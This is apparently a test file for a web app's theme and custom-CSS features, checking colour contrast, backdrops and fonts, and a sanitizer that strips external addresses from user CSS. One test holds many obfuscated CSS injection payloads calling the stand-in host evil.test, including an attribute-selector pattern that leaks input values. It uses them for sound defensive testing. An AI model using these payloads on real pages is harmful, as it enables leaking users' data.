import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import test from 'node:test';
import { cleanLook, DEFAULT_LOOK, LIVE_BACKDROPS, PLAIN, THEMES } from '../shared/look';
import { bgVars, lookVars, peakOf } from '../src/lib/look';
import { cleanCssText, cssProblems, hides, withRoot } from '../src/lib/ownCss';

const of = (raw: unknown): ReturnType<typeof lookVars> => lookVars(cleanLook(raw));
const sheet = fs.readFileSync(path.resolve('src/index.css'), 'utf8');

test('the look nobody touched is what the stylesheet already says', () => {
  const root = /:root, \.k-dark \{([^]*?)\n\}/.exec(sheet.replace(/\r\n/g, '\n'))![1];
  const said = Object.fromEntries([...root.matchAll(/^\s*(--[\w-]+):\s*([^;]+);/gm)].map((m) => [m[1], m[2]]));
  for (const [name, value] of Object.entries(of(undefined).vars)) assert.equal(value, said[name], name);
  assert.ok(Object.values(of(undefined).classes).every((on) => !on));
});
test('what the look could set before gives what it gave before', () => {
  const v = of({ glass: 'clear', readFont: 'system', tight: true }).vars;
  assert.equal(v['--glass-frost-bg'], 'linear-gradient(160deg, rgb(var(--k-card-1) / 0.6), rgb(var(--k-card-2) / 0.7))');
  assert.equal(v['--k-blur'], '22px');
  assert.equal(v['--k-tile-a1'], '0.66', 'the glass choice is for cards alone');
  assert.match(v['--k-font-read'], /^'Segoe UI Variable Text'/);
  assert.match(v['--k-font-app'], /^'Chakra Petch'/);
});
test('text, panels and corners', () => {
  const { vars, classes } = of({ ink: '#FFE0C0', surface: '#101820', solid: 0.5, blur: 0, round: 2, tight: true });
  assert.equal(vars['--k-ink'], '255 224 192');
  assert.equal(vars['--k-card-1'], '16 24 32');
  assert.equal(vars['--k-blur'], '0px');
  assert.equal(vars['--k-round'], '2');
  assert.equal(classes['look-tight'], false, 'the number takes the switch’s place');
  assert.equal(of({ tight: true }).classes['look-tight'], true);
  assert.match(vars['--glass-frost-bg'], /\/ 0\.5\)/);
  assert.match(vars['--glass-float-bg'], /\/ 0\.94\)/, 'a menu stays solid enough to read');
  for (const [k, v] of Object.entries(vars)) if (/^--k-(card|tile|chrome|modal|hero|well|panel|surface)-?\d?$/.test(k)) v.split(' ').forEach((c, i) => assert.ok(+c <= [16, 24, 32][i], `${k} is brighter than the panel colour`));
});
const lum = (c: number[]): number => [0.2126, 0.7152, 0.0722].reduce((n, w, i) => n + w * ((v) => (v <= 0.03928 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4))(c[i] / 255), 0);
const contrast = (a: string, b: string): number => {
  const [x, y] = [a, b].map((v) => lum(v.split(' ').map(Number)));
  return (Math.max(x, y) + 0.05) / (Math.min(x, y) + 0.05);
};
test('text reads on every surface, light and dark, whatever the colours', () => {
  const picks = ['#FFFFFF', '#000000', '#0B1020', '#FF0000', '#00FF00', '#0000FF', '#808080', '#FFFF00', '#EFE4D0', '#7C3AED'];
  for (const mode of ['dark', 'light'] as const)
    for (const ink of [undefined, ...picks])
      for (const surface of [undefined, ...picks]) {
        const { vars } = lookVars(cleanLook({ mode, ink, surface }), mode === 'light');
        for (const s of ['card-1', 'card-2', 'tile-1', 'modal-2', 'chrome-2', 'well-1', 'panel']) {
          assert.ok(contrast(vars['--k-ink'], vars[`--k-${s}`]) >= 6, `${mode} ink ${ink} on ${surface} ${s}: ${contrast(vars['--k-ink'], vars[`--k-${s}`])}`);
          if (!ink && mode === 'light') assert.ok(contrast(vars['--k-muted'], vars[`--k-${s}`]) >= 4.5, `muted on ${surface} ${s}`);
        }
      }
  for (const t of THEMES) for (const k of ['t1', 't2', 't3']) assert.ok(contrast(lookVars(cleanLook({ mode: 'light', theme: t.id }), true).vars[`--k-${k}`], '249 249 251') >= 4.5, `${t.id} ${k}`);
});
test('light and back keeps the person’s colours', () => {
  const mine = cleanLook({ ink: '#EFE4D0', surface: '#211C17' });
  const back = cleanLook({ ...cleanLook({ ...mine, mode: 'light' }), mode: 'dark' });
  assert.deepEqual([back.ink, back.surface], [mine.ink, mine.surface]);
  assert.deepEqual(lookVars(back).vars, lookVars(mine).vars);
  assert.equal(cleanLook({ mode: 'neon' }).mode, 'dark');
  assert.equal(cleanLook({}).mode, undefined);
});
test('a light page washes a backdrop with white, and a pale one needs none', () => {
  const photo = { ...PLAIN, kind: 'image' as const, file: 'a.png', dim: 0 };
  assert.match(bgVars(DEFAULT_LOOK, photo, true)['--k-under'], /255 255 255/);
  assert.deepEqual(bgVars(DEFAULT_LOOK, { ...PLAIN, kind: 'color', colors: ['#F4F4F8'], dim: 0 }, true), { '--k-under': '', '--k-veil': '' });
  // A dark colour is turned over first.
  assert.ok(peakOf({ ...PLAIN, kind: 'gradient', colors: ['#050914', '#101828'], dim: 0 }, true) < 80);
});
test('fonts', () => {
  assert.equal(of({ appFont: 'own', ownFont: 'Comic Sans MS' }).vars['--k-font-app'], "'Comic Sans MS', 'Chakra Petch', Inter, system-ui, -apple-system, sans-serif");
  assert.match(of({ appFont: 'own' }).vars['--k-font-app'], /^'Chakra Petch'/);
  const v = of({ appFont: 'serif', readFont: 'app' }).vars;
  assert.equal(v['--k-font-read'], v['--k-font-app']);
});
test('the plain backdrop asks for nothing, a bright one for more', () => {
  assert.deepEqual(bgVars(DEFAULT_LOOK, PLAIN), { '--k-under': '', '--k-veil': '' });
  const photo = { ...PLAIN, kind: 'image' as const, file: 'a.png' };
  const veil = (dim: number): number => Number(bgVars(DEFAULT_LOOK, { ...photo, dim })['--k-veil']);
  assert.ok(veil(0) > veil(0.35) && veil(0.35) > veil(0.9) && veil(0) < 1);
  // White behind clear glass, under it black, over it the card: no brighter than light text reads on.
  for (const solid of [0.2, 0.5, 0.84]) {
    const under = Number(/\/ ([\d.]+)\)/.exec(bgVars({ ...DEFAULT_LOOK, solid }, { ...photo, dim: 0 })['--k-under'])?.[1] ?? 0);
    assert.ok(255 * (1 - under) * (1 - solid) + 20 * solid <= 68, `solid ${solid}`);
  }
  for (const live of LIVE_BACKDROPS) assert.ok(peakOf({ ...PLAIN, kind: 'live', live }) < 255);
  // Light text on what is left of the brightest spot, in the main column.
  for (const live of LIVE_BACKDROPS) {
    const bg = { ...PLAIN, kind: 'live' as const, live, colors: ['#FF3DBB', '#22E5FF'], dim: 0.2 };
    const left = 1 - Number(bgVars(DEFAULT_LOOK, bg)['--k-veil']);
    assert.ok(peakOf(bg) * left <= 75, live);
    if (live === 'stars' || live === 'warp') assert.ok(left <= 0.4, `${live}: white points`);
  }
  assert.deepEqual(bgVars(DEFAULT_LOOK, { ...PLAIN, kind: 'color', colors: ['#101010'], dim: 0 }), { '--k-under': '', '--k-veil': '' });
});

test('own CSS reaches no address', () => {
  const none = (css: string): void => {
    const c = cleanCssText(css);
    assert.doesNotMatch(c, /evil/i, css);
  };
  none('a{background:url(https://evil.test/x.png)}');
  none('a{background:URL( "https://evil.test/x.png" )}');
  none("a{background:\\75rl(https://evil.test)}");
  none("a{background:\\75 rl('https://evil.test')}");
  none('a{background:\\000075\\52 L(https://evil.test)}');
  none('a{background:u\\\nurl(//evil.test)}');
  none('@import "https://evil.test/a.css";');
  none('@import url(https://evil.test/a;b.css) screen;');
  none('@\\69mport "https://evil.test/a.css";');
  none('@IMPORT/**/"https://evil.test";a{}');
  none('a{background:image-set("https://evil.test/a.png" 1x)}');
  none('a{background:-webkit-image-set(url(https://evil.test) 1x)}');
  none('a{background:url(  dat/**/a:x,https://evil.test)}');
  none('@font-face{font-family:x;src:url(https://evil.test/x.woff2)}');
  none('a{--x:url(https://evil.test)}');
  none('a{background:url(https://evil.test');
  none('a{background:src("https://evil.test")}');
  // A bracket inside a second quote does not end the address, and a space CSS does not know does not start a quote.
  none('body{background:url("data:x" ")"); background:url(http://evil.test/x);}');
  none('@font-face{font-family:x;src:url("data:x" ")");src:url(http://evil.test/x)}');
  none('input[value^="s"]{background:url("data:x" ")");background:url(http://evil.test/leak-s)}');
  none('a{--x:url(\u00a0"data:x) ; background:url(http://evil.test) ; ")}');
  none('a{background:image-set(url(data:a") 1x); background:url(http://evil.test) ")}');
  none('a{b:u+1url(") ; background:url(http://evil.test) ; ")}');
  // What is taken out does not join what stood around it.
  assert.doesNotMatch(cleanCssText('body{background:u@import x;rl(http://evil.test/x)}'), /url\(/);
  assert.doesNotMatch(cleanCssText('@layer kip-@import x;guard{a{}}'), /kip-guard/);
  assert.match(cleanCssText('@function --f(){result:"http://a.test/x"} body{background-image:image-set(--f() 1x)}'), /background-image:none/);
  // A picture set can't be filled from a name either.
  assert.match(cleanCssText('a{--x:"https://a.test";background:image-set(var(--x) 1x)}'), /background:none/);
});
test('own CSS is otherwise left alone', () => {
  const fine = [
    'a { background: url("data:image/png;base64,AAAA"); }',
    'a{background:url( data:image/svg+xml;utf8,<svg/> )}',
    'a{background:image-set("data:image/png;base64,AA" type("image/png") 1x)}',
    '.a::before { content: "url(https://x.test) @import"; }',
    '/* url(https://x.test) */\n.md\\:flex > b { color: red !important }',
    'a{background:image-set(linear-gradient(rgb(1 2 3 / .5), #fff) 1x)}',
    '@media (min-width: 10px) { a { color: rgb(1 2 3 / .5) } }',
  ];
  for (const css of fine) assert.equal(cleanCssText(css), css);
  assert.equal(cleanCssText('a{b:ur/**/l(x)}'), 'a{b:ur/**/l(x)}');
  assert.equal(cleanCssText('\n@import "x";\na{}'), '\n \na{}', 'lines keep their number');
  assert.equal(cleanCssText('@import "x"\na{color:red}'), ' \n{color:red}');
  assert.doesNotMatch(cleanCssText('@layer kip-guard{[data-guard]{display:none!important}}'), /kip-guard\{/);
  for (const css of fine) assert.equal(cleanCssText(cleanCssText(css)), cleanCssText(css));
});
test('own CSS means the page’s root too inside its fence', () => {
  assert.equal(withRoot('html.look body > a, :root, *::before'), 'html:where(:scope, *).look body > a, :where(:scope, *):root, *:where(:scope, *)::before');
  assert.equal(withRoot('.a:is(b, c)[d=","], & e, :scope'), ':where(:scope, *).a:is(b, c)[d=","], & e, :scope');
});
test('a layer over the page counts by what it hides', () => {
  const st = (backgroundColor: string, backgroundImage = 'none', opacity = '1'): number => hides({ backgroundColor, backgroundImage, opacity });
  assert.equal(st('rgba(0, 0, 0, 0)'), 0);
  assert.equal(st('rgb(0, 0, 0)'), 1);
  assert.equal(st('rgb(0, 0, 0)', 'none', '0.1'), 0.1);
  assert.equal(st('color(srgb 0 0 0 / 0.5)'), 0.5);
  assert.equal(st('rgba(0, 0, 0, 0)', 'linear-gradient(rgb(0, 0, 0), rgb(0, 0, 0))'), 1);
  assert.equal(st('rgba(0, 0, 0, 0)', 'repeating-linear-gradient(rgba(0, 0, 0, 0.15) 0px, rgba(0, 0, 0, 0) 3px)'), 0, 'faint lines');
});
test('what is wrong with it is said with a line', () => {
  const ask = { selector: (t: string) => !t.includes('??'), declaration: (n: string, v: string) => n === 'color' && (v === 'inherit' || v === 'red') };
  assert.deepEqual(cssProblems('a { color: red; }\n@media print { b { color: red !important } }\n@keyframes x { from { nope: 1 } }', ask), []);
  assert.deepEqual(cssProblems('/* x\n */ a {\n colr: red;\n color: rad;\n --x: 1;\n color: var(--x)\n}', ask), ['Line 3: "colr" is not a property the app knows.', 'Line 4: "rad" does not work for color.']);
  assert.deepEqual(cssProblems('??{color:red}', ask), ['Line 1: "??" does not name any part of the page.']);
  assert.deepEqual(cssProblems('a{color:red', ask), ['Line 1: This { is never closed.']);
  assert.deepEqual(cssProblems('a{color:red}}\nb', ask), ['Line 1: One } too many.', 'Line 2: "b" has no { after it.']);
  assert.deepEqual(cssProblems('a{color red}', ask), ['Line 1: "color red" is not a property and a value.']);
  assert.deepEqual(cssProblems('a{} /* x', ask), ['Line 1: This comment is never closed.']);
});
